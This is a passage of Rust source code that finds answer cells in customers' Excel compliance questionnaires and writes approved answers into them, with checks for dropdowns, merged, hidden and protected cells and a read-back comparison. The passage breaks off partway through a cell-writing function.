//! Finds the cells a customer's workbook asks to have answered, and writes approved answers into
//! them.
//!
//! The workbook is never rebuilt: every part of the package is copied as it is, and in a sheet
//! only the answered cells are replaced in its XML, each keeping its own style. An answer is
//! written as text, never as a formula. A cell that cannot take the answer safely has no place: a
//! formula, a cell merged over several questions, or a dropdown whose choices cannot be read.
//! What was written is read back and compared with the original cell by cell before the file is
//! handed out.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::io::{Cursor, Write};

use open_compliance_parsers::evidence_documents::file_type::{XLSX, content_matches};
use quick_xml::Reader;
use quick_xml::events::{BytesStart, Event};
use serde::{Deserialize, Serialize};
use utoipa::ToSchema;

use super::active::{Kind, is_inert};
use super::parse::{ParsedQuestion, Spot};
use crate::framework_packs::publisher::xlsx::{Cells, ROWS_MAX, Workbook, cell_position};
use crate::framework_packs::publisher::xml::{attribute, reference};
use crate::limits::TITLE_MAX;

/// Most choices read from one dropdown, and the longest one.
const CHOICES_MAX: usize = 100;
const CHOICE_TEXT_MAX: usize = TITLE_MAX;
/// The same in bytes, with room for spaces around it; a character takes four at most.
const CHOICE_BYTES_MAX: usize = 8 * CHOICE_TEXT_MAX;
/// Most bytes of choices kept for one questionnaire; each question holds its own copy.
pub(super) const CHOICES_BYTES_MAX: usize = 1024 * 1024;
/// Most cells looked at for the choices of one questionnaire's dropdowns.
const LIST_CELLS_MAX: usize = 1_000_000;
/// Most memory the sheets read for dropdown choices may take together. A list on a sheet past it is
/// not read.
const LIST_SHEETS_BYTES_MAX: usize = 16 * 1024 * 1024;
/// What a cell takes besides its text, about.
const CELL_BYTES: usize = 64;
/// The longest list, reference or name read from a dropdown. Excel allows 255 characters in a list.
const LIST_LENGTH_MAX: usize = 1024;
/// Most merged areas, validations and array formulas looked at in one sheet. A sheet with more is
/// not filled in.
const RANGES_MAX: usize = 5_000;
/// The most characters shown of the text an answer replaces.
const REPLACED_TEXT_MAX: usize = 300;
/// The longest number written as a number; Excel keeps 15 digits.
const NUMBER_LENGTH_MAX: usize = 15;

/// Where one answer goes in the customer's file.
#[derive(Clone, Debug, PartialEq, Eq, Deserialize, Serialize, ToSchema)]
#[serde(
    tag = "kind",
    rename_all = "snake_case",
    rename_all_fields = "camelCase"
)]
pub enum AnswerPlace {
    /// A cell of an Excel sheet. In a dropdown it takes the choice, and the text goes into the
    /// comment cell when the sheet has one.
    Cell {
        sheet: String,
        /// The cell, such as D5.
        cell: String,
        #[serde(rename = "commentCell")]
        #[schema(required = true)]
        comment_cell: Option<String>,
        /// The header above the cell, so that a person sees which column was found.
        #[schema(required = true)]
        header: Option<String>,
        #[serde(rename = "commentHeader")]
        #[schema(required = true)]
        comment_header: Option<String>,
        /// Whether the workbook hides the cell: its sheet, row or column.
        hidden: bool,
        /// The start of the text the cell already has, which the answer replaces.
        #[schema(required = true)]
        replaces: Option<String>,
    },
    /// A cell of a table in a Word document, or the content control in it.
    TableCell {
        /// The table's name: the line above it, or `#` and its number.
        table: String,
        /// The row, from 1.
        row: u32,
        /// The column, from 0.
        column: u32,
        #[serde(rename = "commentColumn")]
        #[schema(required = true)]
        comment_column: Option<u32>,
        /// The header above the cell.
        #[schema(required = true)]
        header: Option<String>,
        #[serde(rename = "commentHeader")]
        #[schema(required = true)]
        comment_header: Option<String>,
        /// The start of the text the cell already has, which the answer replaces.
        #[schema(required = true)]
        replaces: Option<String>,
    },
    /// The empty paragraph below a question written as text in a Word document, or a new one.
    Below {
        /// The question among the written ones, from 1.
        question: u32,
        /// The heading the question stands under. Places stored before it was read have none.
        #[serde(default)]
        #[schema(required = true)]
        heading: Option<String>,
    },
    /// A form field of a PDF. It takes the text, or the choice when it offers any.
    Field {
        /// The field's full name in the form.
        name: String,
        /// The page it is on, from 1.
        page: u32,
        /// The most characters it takes.
        #[serde(rename = "maxLength")]
        #[schema(required = true)]
        max_length: Option<u32>,
        /// The start of the text or the choice the field already has, which the answer replaces.
        #[schema(required = true)]
        replaces: Option<String>,
    },
}

/// What the file asks for one question.
#[derive(Clone, Debug, Default, PartialEq, Eq, Deserialize, Serialize)]
pub struct Asked {
    /// `None` when the file has no cell that can take the answer.
    pub place: Option<AnswerPlace>,
    /// The choices of the answer cell's dropdown; empty when it takes any text.
    pub choices: Vec<String>,
}

/// One approved answer and where it goes.
#[derive(Deserialize, Serialize)]
pub struct Filling {
    pub place: AnswerPlace,
    pub choice: Option<String>,
    pub answer: String,
}

/// Whether the file is an Excel workbook that may be kept and given back: no macros, no active
/// content and nothing that reaches out of the file.
pub fn returnable(bytes: &[u8], visitor: bool) -> bool {
    content_matches(XLSX, bytes) && is_inert(bytes, visitor, Kind::Workbook)
}

/// Whether an answer in every place found leaves a file that reads back as it should.
pub fn can_fill(bytes: Vec<u8>, asked: &[Asked]) -> bool {
    fill(bytes, trial(asked)).is_some()
}

/// An answer for every place found.
pub(super) fn trial(asked: &[Asked]) -> Vec<Filling> {
    asked
        .iter()
        .filter_map(|asked| {
            Some(Filling {
                place: asked.place.clone()?,
                choice: asked.choices.first().cloned(),
                answer: "0".to_owned(),
            })
        })
        .collect()
}

/// Whether the file is an archive, as a workbook is, rather than text.
pub fn is_archive(bytes: &[u8]) -> bool {
    bytes.starts_with(b"PK\x03\x04")
}

/// An area of cells, both corners included.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
struct Area {
    rows: (u32, u32),
    columns: (u32, u32),
}

impl Area {
    fn holds(&self, row: u32, column: u32) -> bool {
        (self.rows.0..=self.rows.1).contains(&row)
            && (self.columns.0..=self.columns.1).contains(&column)
    }

    /// `D5` or `D5:E9`.
    fn read(text: &str) -> Option<Self> {
        let (from, to) = text.split_once(':').unwrap_or((text, text));
        let (left, top) = cell_position(from)?;
        let (right, bottom) = cell_position(to)?;
        (left <= right && top <= bottom).then_some(Self {
            rows: (top, bottom),
            columns: (left, right),
        })
    }
}

struct Validation {
    kind: String,
    areas: Vec<Area>,
    formula: String,
    /// The choices as newer versions of Excel store them when one has a comma: quoted as in CSV,
    /// where the formula splits it.
    listed: Option<String>,
}

fn is_hidden(element: &BytesStart<'_>) -> bool {
    attribute(element, "hidden").is_some_and(|hidden| hidden == "1" || hidden == "true")
}

/// What a sheet says about its cells besides their values.
#[derive(Default)]
struct Rules {
    formulas: HashSet<(u32, u32)>,
    formula_areas: Vec<Area>,
    merged: Vec<Area>,
    validations: Vec<Validation>,
    /// The columns that are not shown, from 0, both ends included.
    hidden_columns: Vec<(u32, u32)>,
    hidden_rows: HashSet<u32>,
    is_protected: bool,
}

impl Rules {
    /// Whether the sheet hides the cell's row or column.
    fn is_hidden(&self, row: u32, column: u32) -> bool {
        self.hidden_rows.contains(&row)
            || self
                .hidden_columns
                .iter()
                .any(|(from, to)| (*from..=*to).contains(&column))
    }

    fn read(xml: &str) -> Option<Self> {
        let mut reader = Reader::from_str(xml);
        let mut rules = Self::default();
        let mut cell = None;
        let mut validation: Option<Validation> = None;
        let mut areas = String::new();
        let (mut in_formula, mut in_list, mut in_areas) = (false, false, false);
        let mut ranges = 0usize;
        loop {
            let event = reader.read_event().ok()?;
            let is_empty = matches!(event, Event::Empty(_));
            match event {
                Event::Start(element) | Event::Empty(element) => {
                    match element.local_name().as_ref() {
                        "c" if !is_empty => cell = cell_position(&attribute(&element, "r")?),
                        "f" => {
                            if let Some((column, row)) = cell {
                                rules.formulas.insert((row, column));
                                let kind = attribute(&element, "t").unwrap_or_default();
                                if matches!(kind.as_str(), "array" | "dataTable") {
                                    ranges += 1;
                                    rules
                                        .formula_areas
                                        .push(Area::read(&attribute(&element, "ref")?)?);
                                }
                            }
                        }
                        "col" if is_hidden(&element) => {
                            ranges += 1;
                            let end = |name| attribute(&element, name)?.parse::<u32>().ok();
                            let (from, to) = (end("min")?, end("max")?);
                            rules
                                .hidden_columns
                                .push((from.checked_sub(1)?, to.checked_sub(1)?));
                        }
                        "row" if is_hidden(&element) => {
                            if let Some(row) = attribute(&element, "r") {
                                rules.hidden_rows.insert(row.parse().ok()?);
                            }
                        }
                        "sheetProtection" => {
                            rules.is_protected = attribute(&element, "sheet")
                                .is_some_and(|sheet| matches!(sheet.as_str(), "1" | "true"));
                        }
                        "mergeCell" => {
                            ranges += 1;
                            rules.merged.push(Area::read(&attribute(&element, "ref")?)?);
                        }
                        "dataValidation" => {
                            areas = attribute(&element, "sqref").unwrap_or_default();
                            let found = Validation {
                                kind: attribute(&element, "type").unwrap_or_default(),
                                areas: Vec::new(),
                                formula: String::new(),
                                listed: None,
                            };
                            // An empty element has a type but no formula: it allows anything.
                            validation = (!is_empty).then_some(found);
                        }
                        "formula1" => in_formula = !is_empty,
                        "list" => {
                            in_list = !is_empty;
                            if let Some(validation) = &mut validation {
                                validation.listed = Some(String::new());
                            }
                        }
                        // Validations with a list on another sheet name their cells in an element.
                        "sqref" => in_areas = !is_empty && validation.is_some(),
                        _ => {}
                    }
                }
                Event::End(element) => match element.local_name().as_ref() {
                    "c" => cell = None,
                    "formula1" => in_formula = false,
                    "list" => in_list = false,
                    "sqref" => in_areas = false,
                    "dataValidation" => {
                        if let Some(mut found) = validation.take() {
                            ranges += 1;
                            for area in areas.split_ascii_whitespace() {
                                ranges += 1;
                                if ranges > RANGES_MAX {
                                    return None;
                                }
                                found.areas.push(Area::read(area)?);
                            }
                            rules.validations.push(found);
                        }
                    }
                    _ => {}
                },
                Event::Text(text) => {
                    if in_areas {
                        areas.push_str(&text.xml10_content());
                    } else if let Some(validation) = &mut validation {
                        if in_list && let Some(listed) = &mut validation.listed {
                            listed.push_str(&text.xml10_content());
                        } else if in_formula {
                            validation.formula.push_str(&text.xml10_content());
                        }
                    }
                }
                Event::GeneralRef(entity) => {
                    if let Some(validation) = &mut validation {
                        if in_list && let Some(listed) = &mut validation.listed {
                            listed.push(reference(&entity)?);
                        } else if in_formula {
                            validation.formula.push(reference(&entity)?);
                        }
                    }
                }
                Event::Eof => return Some(rules),
                _ => {}
            }
            if ranges > RANGES_MAX {
                return None;
            }
        }
    }

    fn has_formula(&self, row: u32, column: u32) -> bool {
        self.formulas.contains(&(row, column))
            || self
                .formula_areas
                .iter()
                .any(|area| area.holds(row, column))
    }

    /// The cell in `column` of the question's row, when it shows what is written in it. `None` when
    /// it is in a merged area that starts in another cell, whose text would be lost, or that also
    /// covers another question's row or the question.
    fn shown_at(
        &self,
        spot: &Spot,
        column: u32,
        question_rows: &HashSet<u32>,
    ) -> Option<(u32, u32)> {
        let row = spot.row;
        let Some(area) = self.merged.iter().find(|area| area.holds(row, column)) else {
            return Some((row, column));
        };
        let alone = area.rows.0 == row
            && area.columns.0 == column
            && !area.holds(row, spot.question_column)
            && !(area.rows.0..=area.rows.1.min(ROWS_MAX))
                .any(|other| other != row && question_rows.contains(&other));
        alone.then_some((row, column))
    }
}

/// The names a workbook gives to areas, in lower case.
fn defined_names(workbook: &str) -> Option<HashMap<String, String>> {
    let mut reader = Reader::from_str(workbook);
    let mut names = HashMap::new();
    let mut current: Option<(String, String)> = None;
    loop {
        match reader.read_event().ok()? {
            // A name of one sheet only could stand for another area elsewhere.
            Event::Start(element)
                if element.local_name().as_ref() == "definedName"
                    && attribute(&element, "localSheetId").is_none() =>
            {
                current = Some((attribute(&element, "name")?.to_lowercase(), String::new()));
            }
            Event::End(element) if element.local_name().as_ref() == "definedName" => {
                names.extend(
                    current
                        .take()
                        .filter(|(_, area)| area.len() <= LIST_LENGTH_MAX),
                );
            }
            Event::Text(text) => {
                if let Some((_, area)) = &mut current {
                    area.push_str(&text.xml10_content());
                }
            }
            Event::GeneralRef(entity) => {
                if let Some((_, area)) = &mut current {
                    area.push(reference(&entity)?);
                }
            }
            Event::Eof => return Some(names),
            _ => {}
        }
    }
}

/// One corner of a list's area. A row or column with no `$` moves with the cell that has the list.
fn corner(text: &str, (down, right): (u32, u32)) -> Option<(u32, u32)> {
    let (column_fixed, rest) = match text.strip_prefix('$') {
        Some(rest) => (true, rest),
        None => (false, text),
    };
    let row_fixed = rest.contains('$');
    let (column, row) = cell_position(&rest.replacen('$', "", 1))?;
    Some((
        if row_fixed {
            row
        } else {
            row.checked_add(down)?
        },
        if column_fixed {
            column
        } else {
            column.checked_add(right)?
        },
    ))
}

/// The area of a list: `$A$1:$A$9`, one row of cells, or whole columns such as `$A:$A`.
fn list_area(cells: &str, moved: (u32, u32)) -> Option<Area> {
    let (from, to) = cells.split_once(':').unwrap_or((cells, cells));
    let is_column = |text: &str| !text.contains(|character: char| character.is_ascii_digit());
    let ((top, left), (bottom, right)) = if from != cells && is_column(from) && is_column(to) {
        (
            corner(&format!("{from}$1"), moved)?,
            corner(&format!("{to}${ROWS_MAX}"), moved)?,
        )
    } else {
        (corner(from, moved)?, corner(to, moved)?)
    };
    (top <= bottom && left <= right && (top == bottom || left == right)).then_some(Area {
        rows: (top, bottom),
        columns: (left, right),
    })
}

/// Reads the choices of dropdowns, each sheet and each list once.
struct Lists<'a> {
    book: &'a mut Workbook,
    names: HashMap<String, String>,
    /// By the part that holds the sheet: a formula may spell one sheet's name in many ways.
    sheets: HashMap<String, Option<Cells>>,
    read: HashMap<(String, Area), Option<Vec<String>>>,
    /// Memory the sheets still to be read may take.
    bytes_left: usize,
    /// Cells still to be looked at.
    left: usize,
}

impl Lists<'_> {
    /// The choices of a dropdown in `sheet`, or `None` when they cannot be read.
    fn choices(&mut self, sheet: &str, formula: &str, moved: (u32, u32)) -> Option<Vec<String>> {
        if formula.len() > LIST_LENGTH_MAX {
            return None;
        }
        let formula = formula.trim().trim_start_matches('=');
        if let Some(listed) = formula
            .strip_prefix('"')
            .and_then(|text| text.strip_suffix('"'))
        {
            return usable(listed.replace("\"\"", "\"").split(','));
        }
        let named = self.names.get(&formula.to_lowercase()).cloned();
        let target = named.as_deref().unwrap_or(formula);
        let (source, cells) = match target.rsplit_once('!') {
            Some((name, cells)) => {
                let name = match name.strip_prefix('\'') {
                    Some(quoted) => quoted.strip_suffix('\'')?.replace("''", "'"),
                    None => name.to_owned(),
                };
                (name, cells)
            }
            None if named.is_some() => return None,
            None => (sheet.to_owned(), target),
        };
        let area = list_area(cells, moved)?;
        let key = (self.book.path(&source)?, area);
        if let Some(known) = self.read.get(&key) {
            return known.clone();
        }
        if !self.sheets.contains_key(&key.0) {
            let cells = self.book.cells(&source).filter(|cells| {
                let size = cells
                    .values()
                    .flat_map(|row| row.values())
                    .map(|text| text.len() + CELL_BYTES)
                    .sum();
                let left = self.bytes_left.checked_sub(size);
                self.bytes_left = left.unwrap_or(self.bytes_left);
                left.is_some()
            });
            self.sheets.insert(key.0.clone(), cells);
        }
        if self.left == 0 {
            return None;
        }
        let left = &mut self.left;
        let found = self.sheets.get(&key.0)?.as_ref().and_then(|cells| {
            // Each row counts, whether or not it has a cell in the list.
            let rows = cells.range(area.rows.0..=area.rows.1).take_while(|_| {
                *left = left.saturating_sub(1);
                *left > 0
            });
            usable(rows.flat_map(|(_, row)| {
                row.range(area.columns.0..=area.columns.1)
                    .map(|(_, choice)| choice.as_str())
            }))
        });
        if self.left == 0 {
            return None;
        }
        self.read.insert(key, found.clone());
        found
    }
}

/// The choices of a list whose items may be quoted: `Yes,"Yes, partially",No`.
fn listed_choices(listed: &str) -> Option<Vec<String>> {
    if listed.len() > LIST_LENGTH_MAX {
        return None;
    }
    let mut reader = csv::ReaderBuilder::new()
        .has_headers(false)
        .from_reader(listed.as_bytes());
    let record = reader.records().next()?.ok()?;
    usable(record.iter())
}

/// The choices without blanks and repeats, or `None` when there are none or too many.
pub(super) fn usable<T: AsRef<str>>(choices: impl Iterator<Item = T>) -> Option<Vec<String>> {
    let mut found: Vec<String> = Vec::new();
    let mut known = HashSet::new();
    for choice in choices {
        let choice = choice.as_ref();
        // One long cell may be named by the dropdown of every question, so it is not read through.
        if choice.len() > CHOICE_BYTES_MAX {
            return None;
        }
        let choice = choice.trim();
        if choice.is_empty() || known.contains(choice) {
            continue;
        }
        if found.len() == CHOICES_MAX
            || choice.chars().count() > CHOICE_TEXT_MAX
            || choice.chars().any(char::is_control)
        {
            return None;
        }
        known.insert(choice.to_owned());
        found.push(choice.to_owned());
    }
    (!found.is_empty()).then_some(found)
}

fn cell_name(row: u32, column: u32) -> String {
    let mut letters = Vec::new();
    let mut left = column + 1;
    while left > 0 {
        letters.push(char::from(b'A' + ((left - 1) % 26) as u8));
        left = (left - 1) / 26;
    }
    letters.iter().rev().collect::<String>() + &row.to_string()
}

/// What the workbook asks for each question, in their order.
pub fn locate(bytes: Vec<u8>, visitor: bool, questions: &[ParsedQuestion]) -> Vec<Asked> {
    let mut asked = vec![Asked::default(); questions.len()];
    let book = if visitor {
        Workbook::visitor(bytes)
    } else {
        Workbook::open(bytes)
    };
    let Some(mut book) = book else {
        return asked;
    };
    let Some(names) = book
        .part("xl/workbook.xml")
        .and_then(|workbook| defined_names(&workbook))
    else {
        return asked;
    };
    let mut lists = Lists {
        book: &mut book,
        names,
        sheets: HashMap::new(),
        read: HashMap::new(),
        bytes_left: LIST_SHEETS_BYTES_MAX,
        left: LIST_CELLS_MAX,
    };
    let mut kept = 0;
    let mut sheets: BTreeMap<&str, Vec<(usize, &Spot)>> = BTreeMap::new();
    for (index, question) in questions.iter().enumerate() {
        if let Some(spot) = &question.spot {
            sheets.entry(&spot.sheet).or_default().push((index, spot));
        }
    }
    for (sheet, spots) in sheets {
        let Some((_, xml)) = lists.book.sheet_part(sheet) else {
            continue;
        };
        let Some(rules) = Rules::read(&xml) else {
            continue;
        };
        let Some(texts) = lists.book.cells(sheet) else {
            continue;
        };
        let question_rows: HashSet<u32> = spots.iter().map(|(_, spot)| spot.row).collect();
        // In a protected sheet the customer leaves the cells to fill in open. Where every answer
        // and comment cell is closed, the protection says nothing about them.
        let formats = rules
            .is_protected
            .then(|| lists.book.formats(&xml))
            .flatten()
            .filter(|formats| {
                spots.iter().any(|(_, spot)| {
                    std::iter::once(spot.answer_column)
                        .chain(spot.comment_column)
                        .any(|column| !formats.is_locked(spot.row, column))
                })
            });
        let is_closed = |row: u32, column: u32| {
            formats
                .as_ref()
                .is_some_and(|formats| formats.is_locked(row, column))
        };
        let page = Page {
            name: sheet,
            rules: &rules,
            texts: &texts,
            question_rows: &question_rows,
            is_closed: &is_closed,
        };
        let mut found = Vec::new();
        for (index, spot) in spots {
            let Some(asks) = ask(&mut lists, &page, spot) else {
                continue;
            };
            kept += asks.choices.iter().map(String::len).sum::<usize>();
            if kept > CHOICES_BYTES_MAX {
                break;
            }
            found.push((index, asks));
        }
        // A sheet that cannot be written, however its rows are laid out, is found out now and not
        // when the answers are ready.
        if can_fill_sheet(
            &xml,
            found.iter().filter_map(|(_, asks)| asks.place.as_ref()),
        ) {
            for (index, asks) in found {
                asked[index] = asks;
            }
        }
    }
    asked
}

/// Whether every one of `places`, all in the sheet `xml`, can be written.
fn can_fill_sheet<'a>(xml: &str, places: impl Iterator<Item = &'a AnswerPlace>) -> bool {
    let mut changes = Changes::new();
    for place in places {
        let AnswerPlace::Cell {
            cell, comment_cell, ..
        } = place
        else {
            return false;
        };
        for cell in std::iter::once(cell).chain(comment_cell) {
            let Some((column, row)) = cell_position(cell) else {
                return false;
            };
            let content = Content::Number("0".to_owned());
            let earlier = changes.entry(row).or_default().insert(column, content);
            if earlier.is_some() {
                return false;
            }
        }
    }
    fill_sheet(xml, &changes).is_some()
}

/// A sheet whose answer cells are looked for.
struct Page<'a> {
    name: &'a str,
    rules: &'a Rules,
    texts: &'a Cells,
    question_rows: &'a HashSet<u32>,
    /// Whether the customer closed the cell at a row and a column to changes.
    is_closed: &'a dyn Fn(u32, u32) -> bool,
}

fn ask(lists: &mut Lists<'_>, page: &Page<'_>, spot: &Spot) -> Option<Asked> {
    let Page {
        name: sheet,
        rules,
        texts,
        question_rows,
        is_closed,
    } = *page;
    let (row, column) = rules.shown_at(spot, spot.answer_column, question_rows)?;
    if rules.has_formula(row, column) || is_closed(row, column) {
        return None;
    }
    let mut choices = Vec::new();
    if let Some((validation, first)) = rules.validations.iter().find_map(|validation| {
        validation
            .areas
            .iter()
            .any(|area| area.holds(row, column))
            .then(|| (validation, validation.areas[0]))
    }) {
        match validation.kind.as_str() {
            "list" => {
                let moved = (
                    row.checked_sub(first.rows.0)?,
                    column.checked_sub(first.columns.0)?,
                );
                choices = match &validation.listed {
                    Some(listed) => listed_choices(listed)?,
                    None => lists.choices(sheet, &validation.formula, moved)?,
                };
            }
            // A number or a date, which an answer in words is not.
            "whole" | "decimal" | "date" | "time" => return None,
            _ => {}
        }
    }
    let text = |(row, column): (u32, u32)| texts.get(&row)?.get(&column);
    let comment = spot
        .comment_column
        .and_then(|column| rules.shown_at(spot, column, question_rows))
        .filter(|at| {
            // A comment never replaces the customer's text; an answer says what it replaces.
            *at != (row, column)
                && !rules.is_hidden(at.0, at.1)
                && !is_closed(at.0, at.1)
                && text(*at).is_none()
                && !rules.has_formula(at.0, at.1)
                && !rules.validations.iter().any(|validation| {
                    matches!(
                        validation.kind.as_str(),
                        "list" | "whole" | "decimal" | "date" | "time"
                    ) && validation.areas.iter().any(|area| area.holds(at.0, at.1))
                })
        });
    Some(Asked {
        place: Some(AnswerPlace::Cell {
            sheet: sheet.to_owned(),
            cell: cell_name(row, column),
            comment_cell: comment.map(|(row, column)| cell_name(row, column)),
            header: spot.answer_name.clone(),
            comment_header: comment.and(spot.comment_name.clone()),
            hidden: lists.book.is_hidden(sheet) || rules.is_hidden(row, column),
            replaces: text((row, column)).map(|text| shortened(text.trim())),
        }),
        choices,
    })
}

/// The start of a text, with a mark where it goes on.
pub(super) fn shortened(text: &str) -> String {
    match text.char_indices().nth(REPLACED_TEXT_MAX) {
        Some((end, _)) => format!("{}…", &text[..end]),
        None => text.to_owned(),
    }
}

/// The text with line breaks as `\n` and without the characters XML cannot hold.
pub(super) fn storable(text: &str) -> String {
    text.replace("\r\n", "\n")
        .replace('\r', "\n")
        .chars()
        .filter(|character| {
            matches!(character, '\t' | '\n')
                || (!character.is_control() && !matches!(character, '\u{fffe}' | '\u{ffff}'))
        })
        .collect()
}

/// What one cell gets.
#[derive(Clone, Debug, PartialEq, Eq)]
enum Content {
    Text(String),
    Number(String),
    Boolean(bool),
}

impl Content {
    /// A choice from a list of numbers is a number, and TRUE or FALSE a truth value, as Excel
    /// stores them when they are picked.
    fn choice(choice: &str) -> Self {
        if matches!(choice, "TRUE" | "FALSE") {
            return Self::Boolean(choice == "TRUE");
        }
        let digits = choice.strip_prefix('-').unwrap_or(choice);
        let (whole, fraction) = digits.split_once('.').unwrap_or((digits, "0"));
        let is_number = [whole, fraction]
            .iter()
            .all(|part| !part.is_empty() && part.bytes().all(|byte| byte.is_ascii_digit()))
            && (whole == "0" || !whole.starts_with('0'))
            && digits.len() <= NUMBER_LENGTH_MAX;
        if is_number {
            Self::Number(choice.to_owned())
        } else {
            Self::text(choice)
        }
    }

    /// The text as a sheet stores it: line breaks as `\n`, no character XML cannot hold, and an
    /// underscore escaped where Excel would read `_x0041_` as a letter.
    fn text(text: &str) -> Self {
        let text = storable(text);
        let mut stored = String::with_capacity(text.len());
        for (at, character) in text.char_indices() {
            let escape = &text.as_bytes()[at..];
            if escape.len() >= 7
                && escape.starts_with(b"_x")
                && escape[6] == b'_'
                && escape[2..6].iter().all(u8::is_ascii_hexdigit)
            {
                stored.push_str("_x005F_");
            } else {
                stored.push(character);
            }
        }
        Self::Text(stored)
    }

    fn stored(&self) -> &str {
        match self {
            Self::Text(text) | Self::Number(text) => text,
            Self::Boolean(true) => "TRUE",
            Self::Boolean(false) => "FALSE",
        }
    }
}

/// What a sheet's cells get, by row and then by 0-based column.
type Changes = BTreeMap<u32, BTreeMap<u32, Content>>;

/// The workbook with the answers in their cells, or `None` when it cannot be filled in without
/// changing anything else.
pub fn fill(bytes: Vec<u8>, answers: Vec<Filling>) -> Option<Vec<u8>> {
    if !returnable(&bytes, false) {
        return None;
    }
    let mut sheets: BTreeMap<String, Changes> = BTreeMap::new();
    for filling in answers {
        let AnswerPlace::Cell {
            sheet,
            cell,
            comment_cell,
            ..
        } = filling.place
        else {
            return None;
        };
        let changes = sheets.entry(sheet).or_default();
        let mut put = |cell: &str, content| {
            let (column, row) = cell_position(cell)?;
            let earlier = changes.entry(row).or_default().insert(column, content);
            earlier.is_none().then_some(())
        };
        match filling.choice {
            Some(choice) => {
                // The choice repeated as text adds nothing to the comment.
                if let Some(comment) = comment_cell.filter(|_| choice != filling.answer) {
                    put(&comment, Content::text(&filling.answer))?;
                }
                put(&cell, Content::choice(&choice))?;
            }
            None => put(&cell, Content::text(&filling.answer))?,
        }
    }

    let mut book = Workbook::open(bytes.clone())?;
    let mut parts: HashMap<String, String> = HashMap::new();
    for (sheet, changes) in &sheets {
        let (path, xml) = book.sheet_part(sheet)?;
        // Two names for one part would write it twice.
        if parts.insert(path, fill_sheet(&xml, changes)?).is_some() {
            return None;
        }
    }
    let names: Vec<String> = book.sheet_names().map(str::to_owned).collect();
    let mut calculated = false;
    for name in &names {
        calculated |= match book.sheet_part(name) {
            Some((_, xml)) => ["<f>", "<f ", ":f>", ":f "]
                .iter()
                .any(|tag| xml.contains(tag)),
            None => true,
        };
    }
    if calculated {
        // A score the customer works out from the answers is worked out again on opening.
        let workbook = book.part("xl/workbook.xml")?;
        parts.insert("xl/workbook.xml".to_owned(), recalculated(&workbook)?);
    }
    let filled = repack(&bytes, &parts)?;
    if !returnable(&filled, false) {
        return None;
    }

    // Nothing but the answers may have changed.
    let mut before = Workbook::open(bytes)?;
    let mut after = Workbook::open(filled.clone())?;
    if !after.sheet_names().eq(names.iter().map(String::as_str)) {
        return None;
    }
    for name in &names {
        let mut expected = before.cells(name);
        if let (Some(cells), Some(changes)) = (&mut expected, sheets.get(name)) {
            for (row, columns) in changes {
                for (column, content) in columns {
                    cells
                        .entry(*row)
                        .or_default()
                        .insert(*column, content.stored().to_owned());
                }
            }
        }
        if after.cells(name) != expected {
            return None;
        }
    }
    Some(filled)
}

/// The package with `parts` replaced and every other entry copied as it is stored.
pub(super) fn repack(bytes: &[u8], parts: &HashMap<String, String>) -> Option<Vec<u8>> {
    let mut archive = zip::ZipArchive::new(Cursor::new(bytes)).ok()?;
    let mut writer = zip::ZipWriter::new(Cursor::new(Vec::with_capacity(bytes.len())));
    let mut written = 0;
    for index in 0..archive.len() {
        let entry = archive.by_index_raw(index).ok()?;
        let name = entry.name().ok()?.into_owned();
        let Some(text) = parts.get(&name) else {
            writer.raw_copy_file(entry).ok()?;
            continue;
        };
        let options = zip::write::SimpleFileOptions::default()
            .compression_method(zip::CompressionMethod::Deflated)
            .last_modified_time(entry.last_modified().unwrap_or_default());
        writer.start_file(name, options).ok()?;
        writer.write_all(text.as_bytes()).ok()?;
        written += 1;
    }
    (written == parts.len()).then_some(())?;
    Some(writer.finish().ok()?.into_inner())
}

/// The namespace prefix of an element's name, with its colon: `x:` in `x:row`.
fn prefix(element: &BytesStart<'_>) -> String {
    let name = element.name();
    let name: &str = name.as_ref();
    name.rfind(':')
        .map(|at| name[..=at].to_owned())
        .unwrap_or_default()
}

/// The start tag again, without the attributes in `removed` and with `added`.
fn tag(
    element: &BytesStart<'_>,
    removed: &[&str],
    added: &[(&str, &str)],
    is_empty: bool,
) -> Option<String> {
    let mut tag = format!("<{}", element.name().as_ref());
    for attribute in element.attributes() {
        let attribute = attribute.ok()?;
        let key: &str = attribute.key.as_ref();
        if removed.contains(&key) || added.iter().any(|(name, _)| *name == key) {
            continue;
        }
        // The value is still escaped as the file had it, in the quotes it can stand in.
        let quote = if attribute.value.contains('"') {
            '\''
        } else {
            '"'
        };
        tag.push_str(&format!(" {key}={quote}{}{quote}", attribute.value));
    }
    for (name, value) in added {
        tag.push_str(&format!(" {name}=\"{value}\""));
    }
    tag.push_str(if is_empty { "/>" } else { ">" });
    Some(tag)
}

/// The workbook part, told to work out every formula when it is opened.
fn recalculated(xml: &str) -> Option<String> {
    const RECALCULATE: (&str, &str) = ("fullCalcOnLoad", "1");
    let mut reader = Reader::from_str(xml);
    let mut after = None;
    loop {
        let start = usize::try_from(reader.buffer_position()).ok()?;
        let event = reader.read_event().ok()?;
        let end = usize::try_from(reader.buffer_position()).ok()?;
        let is_empty = matches!(event, Event::Empty(_));
        let closed = match event {
            Event::Start(element) | Event::Empty(element)
                if element.local_name().as_ref() == "calcPr" =>
            {
                let tag = tag(&element, &[], &[RECALCULATE], is_empty)?;
                return Some(format!("{}{tag}{}", &xml[..start], &xml[end..]));
            }
            Event::Empty(element) => {
                Some((element.local_name().as_ref().to_owned(), prefix(&element)))
            }
            Event::End(element) => {
                let name = element.name();
                let name: &str = name.as_ref();
                let at = name.rfind(':').map_or(0, |at| at + 1);
                Some((name[at..].to_owned(), name[..at].to_owned()))
            }
            Event::Eof => break,
            _ => None,
        };
        // The elements the schema puts before calcPr.
        if let Some((name, prefix)) = closed
            && matches!(
                name.as_str(),
                "sheets" | "functionGroups" | "externalReferences" | "definedNames"
            )
        {
            after = Some((end, prefix));
        }
    }
    let (at, prefix) = after?;
    let (name, value) = RECALCULATE;
    Some(format!(
        "{}<{prefix}calcPr {name}=\"{value}\"/>{}",
        &xml[..at],
        &xml[at..]
    ))
}

/// Writes the cells of one row that come before `until`, or all that are left.
fn write_before(
    out: &mut String,
    left: &mut BTreeMap<u32, Content>,
    until: Option<u32>,
    row: u32,
    prefix: &str,
    style: &dyn Fn(u32) -> Option<String>,
) {
    while let Some((&column, _)) = left.first_key_value()
        && until.is_none_or(|until| column < until)
        && let Some((_, content)) = left.pop_first()
    {
        write_cell(out, row, column, prefix, style(column).as_deref(), &content);
    }
}

fn write_cell(
    out: &mut String,
    row: u32,
    column: u32,
    prefix: &str,
    style: Option<&str>,
    content: &Content,
) {
    let name = cell_name(row, column);
